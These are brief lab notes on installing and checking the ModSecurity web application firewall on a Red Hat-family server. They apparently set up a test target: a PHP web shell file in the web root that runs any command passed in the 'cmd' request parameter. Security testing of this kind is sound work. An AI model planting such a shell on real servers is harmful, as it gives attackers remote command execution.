
## Mod_Security
### How to install:
	sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
### How to verify it successfully installed:
	sudo httpd -M | grep security2
	# Might look like an error but we're just looking for a reponse
	
	cat error_log | grep ModSecurity
	# Should see some logs

## Default WebShell File

 - Start by editing this file: `nano /var/www/html/shell.php`
- Write in this simple page:

		<?php
		if(isset($_REQUEST['cmd'])){
		$cmd = ($_REQUEST['cmd']);
		system($cmd);
		}
		?>